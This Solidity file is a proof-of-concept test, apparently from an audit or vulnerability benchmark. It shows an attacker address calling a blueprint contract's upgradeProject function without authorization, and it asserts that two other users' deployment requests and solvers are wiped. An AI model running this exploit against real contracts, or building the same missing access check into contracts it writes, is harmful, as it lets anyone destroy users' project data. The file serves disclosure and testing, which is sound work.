// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_421_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xB0B);
        _attacker(attacker);

        address alice = address(0xA11CE1);
        address carol = address(0xCA201);

        bytes32 pid1 = bytes32(uint256(0x1001));
        bytes32 pid2 = bytes32(uint256(0x1002));

        _createDeploymentProject(alice, pid1);
        _createDeploymentProject(carol, pid2);

        _assertDeploymentExists(pid1);
        _assertDeploymentExists(pid2);

        bool ok1 = _bypass(
            "upgradeProjectSweep1",
            address(blueprint),
            abi.encodeWithSignature("upgradeProject(bytes32)", pid1)
        );
        bool ok2 = _bypass(
            "upgradeProjectSweep2",
            address(blueprint),
            abi.encodeWithSignature("upgradeProject(bytes32)", pid2)
        );

        assertTrue(ok1, "unauthorized upgradeProject failed for project 1");
        assertTrue(ok2, "unauthorized upgradeProject failed for project 2");

        _assertDeploymentWiped(pid1);
        _assertDeploymentWiped(pid2);
    }

    function _createDeploymentProject(address user, bytes32 pid) private {
        vm.prank(user);
        blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "https://server");
    }

    function _assertDeploymentExists(bytes32 pid) private view {
        (, , bytes32[] memory ids) = blueprint.getProjectInfo(pid);
        assertEq(ids.length, 1, "deployment request was not created");
    }

    function _assertDeploymentWiped(bytes32 pid) private view {
        (address solver, , bytes32[] memory ids) = blueprint.getProjectInfo(pid);
        assertEq(ids.length, 0, "deployment request ID was not wiped");
        assertEq(solver, address(0), "proposed solver was not wiped");
    }
}
